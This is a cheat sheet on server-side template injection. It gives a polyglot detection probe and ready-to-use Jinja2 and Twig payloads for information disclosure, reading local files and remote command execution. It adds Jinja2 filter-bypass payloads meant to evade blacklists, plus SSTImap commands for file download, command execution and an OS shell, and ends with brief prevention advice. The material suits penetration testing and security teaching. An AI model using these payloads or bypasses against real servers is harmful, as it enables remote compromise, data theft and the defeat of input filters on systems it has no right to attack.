### What is It:
A server side vulnerability where user input is passed directly into a templating engine, which may lead to code execution which can be an attack vector for remote server compromise, local file inclusion, or data exfiltration. 
### How to Find It
To identify SSTI you must first inject special characters commonly evaluated by templating engines into the input field. If you get an error or evaluation you can confirm SSTI. This can be done using the payload `${{<%[%'"}}%\.` which contains the most common special characters in templating engines. 

### How to Exploit it:
Before you can use SSTI to escalate to initial access you have to identify the backend templating engine to tailor payloads accordingly. This can be done using the below decision tree:
![[diagram.png]]
After observing which payloads properly evaluate you can customize payloads accordingly. 

#### Commands:

| Command                                                                                 | Description                   |
| --------------------------------------------------------------------------------------- | ----------------------------- |
| `{{ config.items() }}`, `{{ self.__init__.__globals__.__builtins__ }}`                  | Jinja2 Information Disclosure |
| `{{ self.__init__.__globals__.__builtins__.open("/path/to/file").read() }}`             | Jinja2 LFI                    |
| `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('COMMAND').read() }}` | Jinja2 RCE                    |
| `{{ _self }}`                                                                           | Twig Information Disclosure   |
| `{{ "/path/to/file"\|file_excerpt(1,-1) }}`                                             | Twig LFI                      |
| `{{ ['COMMAND'] \| filter('system') }}`                                                 | Twig RCE                      |

#### Jinja2 Filter Bypasses
Applications often blacklist `__`, `.`, or keywords like `class`/`subprocess`, which breaks the standard payloads above. These reach the same objects without the blocked characters. Reach for these the moment an obvious Jinja2 payload is rejected rather than assuming it's patched.

| Payload                                                                                                      | Description                                            |
| ------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------ |
| `{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}`                     | RCE via the `request` object globals                   |
| `{{ ()\|attr('__class__')\|attr('__base__') }}`                                                              | `attr()` instead of dotted access when `.` is filtered |
| `{{ request['application']['__globals__'] }}`                                                                | Bracket access when `.` is filtered                    |
| `{{ self['__init__']['__globals__'] }}`                                                                      | Bracket access variant                                 |
| `{% set x=request.args.c %}{{ ()\|attr(x) }}` with `?c=__class__`                                            | Pull the blocked string in via a request parameter     |
| `{{ self.__init__.__globals__.__builtins__['__imp'+'ort__']('os').popen('id').read() }}`                     | Concatenate to rebuild a blacklisted keyword           |

#### SSTIMap
```Bash
#1
git clone https://github.com/vladko312/SSTImap
#2
cd SSTImap
#3
pip3 install -r requirements.txt
#4
python3 sstimap.py
#5
python3 sstimap.py -u http://IP:PORT/endpoint
#6
python3 sstimap.py -u http://IP:PORT/endpoint -D '/path/to/remote/file' './local/path'
#7
python3 sstimap.py -u http://IP:PORT/endpoint -S COMMAND
#8
python3 sstimap.py -u http://IP:PORT/endpoint --os-shell

```

### How to Prevent It:
To prevent SSTI vulnerabilities it is best to avoid passing user input directly from a function parameter directly into the rendering engine. Instead, application engineers should sanitize and valid user input along with blocking dangerous functions that execute system commands and segmenting the execution environment away from the client-influenced application side.